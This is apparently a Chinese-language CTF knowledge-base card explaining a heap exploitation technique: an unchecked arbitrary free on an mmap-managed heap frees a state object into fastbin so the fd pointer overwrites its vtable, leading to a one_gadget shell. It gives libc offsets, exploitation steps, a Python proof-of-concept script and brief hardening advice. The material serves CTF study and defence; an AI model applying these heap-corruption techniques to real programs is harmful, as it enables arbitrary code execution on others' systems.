---
id: ctf-pwn-mmap-heap-arbitrary-free-state-vtable-fastbin-onegadget
title: mmap 自管理堆 + 无范围校验的任意 free：把带 vtable 指针的状态对象 free 进 fastbin 让 fd 覆盖首字段，vtable 指向预先 free 的伪造块，*(vtable+8) 中的 one_gadget 被菜单循环调用
type: scenario
domain: ctf
path: ctf/pwn
technique: mmap-heap-arbitrary-free-state-vtable-fastbin-hijack-onegadget
tags:
- ctf/pwn
- heap
- mmap
- arbitrary-free
- fastbin
- unsorted-bin
- vtable
- one-gadget
- libc-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1414
  verified_at: '2026-12-20T08:43:51+08:00'
  notes: 已对照原文题解与脚本核对：0x2000 mmap 自管理堆、free 无范围校验、state 为 0x20 对象且 *state=vtable、伪造 chunk 泄地址（libc 偏移 0x1BEB00）、fastbin fd 覆盖 vtable、one_gadget 0xe75f0 与 *(vtable+8) 菜单调用链均与原文一致；PoC 为脚本精简且标注按目标布局核对，未复跑。
url: /docs/ctf/pwn/ctf-pwn-mmap-heap-arbitrary-free-state-vtable-fastbin-onegadget/
draft: false
kb_aliases:
- mmap 堆题任意 free
- 状态对象 vtable 劫持
- fastbin fd 覆盖 vtable 指针
- fake chunk 放 one_gadget
- 按偏移 free 无范围校验
---

## 一句话结论

题目自己 `mmap` 一块 0x2000 的内存当"堆"，菜单提供按偏移的 write/free/leak，但 free 不校验偏移是否落在 mmap 范围内，因此可对任意地址 free。主循环每轮执行 `*((state->vtable)+8)()`，而 `state` 是 malloc 出来的 0x20 状态对象、首 qword 存 vtable 指针：先让 fastbin 头指向 mmap 堆里预先 free 的伪造块，再用任意 free 把 state 释放进 fastbin——glibc 写入的 fd 正好覆盖 state 的首 qword（原 vtable 指针），使 `state->vtable` 变成指向伪造块的地址；该伪造块 +8 处预放 libc 的 one_gadget，下一轮菜单调用即跳到 one_gadget。

## 原理

- **程序布局**：程序 `mmap` 0x2000 的缓冲当外部堆，菜单只有 write(length, offset, data)、free(offset)、leak(offset) 三个堆操作，地址都由 `mmap_base + offset` 换算。free 不做 `0 <= offset < 0x2000` 之类的范围校验 → **任意地址 free**。
- **状态对象与 vtable 调用**：程序另 malloc 一个 0x20 的 state 对象，初始化 `*state = vtable`；vtable 有两个函数指针 `*vtable = &bye`、`*(vtable+8) = &menu`。主循环每轮执行 `*((state->vtable)+8)()`，即先读 `*state` 取 vtable，再取 vtable+8 调用。
- **伪造 chunk 泄地址**：在 mmap 缓冲里写好伪造的 chunk 头（0x21 小块、0x91/0x421 较大块、0x31 等），用 free(offset) 依次把它们放进 fastbin 与 unsorted bin：glibc 会把 fd/bk（fastbin 的下一块指针、unsorted 的 main_arena 指针）写进这些"chunk"的用户区，再用 leak(offset) 把该 qword 读出来，就能泄出 mmap 基址、主堆地址与 libc 基址（原题环境 libc 泄露点对应偏移 0x1BEB00）。
- **fastbin fd 覆盖 vtable**：state 是 0x20 的 fastbin 块（大小 0x21）。先让 fastbin 头指向 mmap 堆里的伪造 0x20 块（把该伪造块 free 进 fastbin），再对 state 发起 free：glibc 把 state 压进 fastbin 时只往其用户区首 qword 写 `fd = 当前 fastbin 头 = 伪造块地址`——而首 qword 正是 `state->vtable`。于是程序再读 `*state` 得到的是伪造块地址，`*(伪造块 + 8)` 就是 vtable+8 这个槽。
- **one_gadget**：在伪造块的 +0/+8 处预先写入两次 libc 的 one_gadget（原题 libc + 0xe75f0）。菜单循环下一轮执行 `*((state->vtable)+8)()` 即 `*(伪造块+8)`，跳到 one_gadget 拿 shell。
- **为什么 free(state) 能过 glibc 检查**：state 自身的 chunk 头（state - 0x10）是合法的 0x21 头，glibc 只按其 size 链入 fastbin，不验证释放地址是否来自用户态 mmap 区域。

## 触发条件

- 菜单式堆题：允许按偏移对一块自 mmap 的缓冲做 write/free/leak，且 free 缺少 `offset < mmap_size` 等边界校验（或能被负数/整数溢出绕过）。
- 主循环会读取一个堆上状态对象的函数指针/vtable 并调用。
- 目标 libc 存在可用的 one_gadget（偏移按环境确定，原题 0xe75f0）。

## 利用步骤

1. 逆向菜单：确认 write/free/leak 的 `mmap_base + offset` 换算、state 的 0x20 分配及 `*((state->vtable)+8)()` 调用形式。
2. 在 mmap 缓冲多个副本（如 0x0 / 0x800 / 0x1800）写入同一组伪造 chunk：`0x21、0x21、0x421、0x21、0x21、0x31` 各带 `prev_size=0` 与用户区数据。
3. 先把小块 free 进 fastbin 填满/占位，再把 0x421 大块 free 进 unsorted bin；用 leak 读回 fd/bk，按偏移差值算出 mmap、heap 与 libc 基址（PoC：`addr & 0xffffffffff00 - 0x1BEB00`）。
4. 算 `one_gadget = libc + 0xe75f0`，在 mmap 堆中作为 fastbin 头目标的那个伪造 0x20 块上写 `p64(one_gadget) * 2`（+8 即 vtable 的第 2 个槽）。
5. 再调 write 把 fastbin fd 链指向伪造块（原文在 0x700 等位置写入指向伪造块的指针），随后用无范围校验的 free 对 state 附近地址发起 free（脚本 `target = heap + 0x290 - 0x30; free_heap(target - mmap)`）。
6. 返回菜单：`state->vtable` 已被 fastbin fd 写成伪造块地址，`*(vtable+8)` 为 one_gadget，触发即拿 shell。

## PoC

```python
# 按原文脚本精简（偏移/libc 常量来自原题环境，本会话未复跑）
x = (p64(0) + p64(0x21) + b"2" * 0x10 + p64(0) + p64(0x91) + b"1" * 0x80) * 8
write_heap(len(x), 0x1000, x)
for k in range(7):
    free_heap(0x1000 + 0x10 + 0xb0 * k)          # 伪造小块/大块进 fastbin

# data1 = [0x21, 0x21, 0x421, 0x21, 0x21, 0x31] 六连伪造块，分别写入 0x0/0x800/0x1800
data1 = heap1 + heap2 + heap3 + heap4 + heap5 + heap6
write_heap(len(data1), 0x000, data1)
write_heap(len(data1), 0x800, data1)
write_heap(len(data1), 0x1800, data1)

free_heap(0x1800 + len(heap1) + 0x10)                          # heap2 进 fastbin
free_heap(0x1800 + len(heap1 + heap2 + heap3) + 0x10)          # heap4 进 fastbin
free_heap(0x1800 + len(heap1 + heap2 + heap3 + heap4) + 0x10)  # heap5 进 fastbin
# leak fd/bk -> 还原 mmap / heap / libc 基址
mmap = leak_heap(0x1800 + len(heap1 + heap2 + heap3 + heap4) + 0x10) & 0xFFFFFFFFFF
libc = (leak_heap(len(heap1 + heap2) + 0x10 + 0x800) & 0xFFFFFFFFFF00) - 0x1BEB00
one  = libc + 0xe75f0
# 伪造 vtable 槽（+8 即 one_gadget）
write_heap(len(p64(one)) * 2, 0x1800 + len(heap1 + heap2 + heap3 + heap4), p64(one) * 2)
# 任意 free 命中 state，fd 覆盖 state 首字段（vtable）
free_heap(heap + 0x290 - 0x30 - mmap)
p.interactive()
```

说明：heap/mmap 地址由前面 leak 与 `addr - 0x290` 关系推出；Pop 中的具体偏移与尺寸需按目标程序布局核对。

## 变体与关联

- [[binary-pwn-heap-house-of-orange-single-free-fastbin-malloc-hook-onegadget]]：同样用 unsorted 泄 libc + fastbin 毒化打 one_gadget，但目标是 `__malloc_hook`；本卡目标是被 vtable 调用的状态对象。
- [[ctf-pwn-custom-freelist-uaf-unchecked-next-arbitrary-alloc-function-table]]：自研空闲链表不校验 next → 任意分配覆写函数表；本卡借的是 glibc fastbin 在"自管理 mmap 堆"上的任意 free。
- [[binary-pwn-heap-fsop-house-of-some-arbitrary-read-write]]：另一类函数指针劫持（FSOP），对照理解。
- 变体：主循环若调用的是 C++ 对象虚表，同样把对象 free 进 fastbin 让 fd 覆盖 vptr；存在 tcache 时需先填满 tcache（或走 fastbin 双链）；若 free 校验偏移范围，可找 mmap 范围内已存在的合法 chunk 头或借整数溢出。

## 检测与防御

- **出题/加固**：对 write/free/leak 的 offset 做 `offset + len <= mmap_size` 的边界校验；状态对象的函数指针表放只读页或移出可被 free 影响的对象；对释放地址做来源校验（是否属于本堆 arena）。
- **检测**：审计"按偏移换算地址后直接 free/写"的实现；运行时监控向非堆区/非 mmap 区的 free 与非正常 chunk 链（fastbin fd 指向非 heap 区域）。
- **边界**：本卡基于原题环境（无 tcache 的 libc、无偏移校验），glibc 版本或菜单实现不同时利用链需调整。
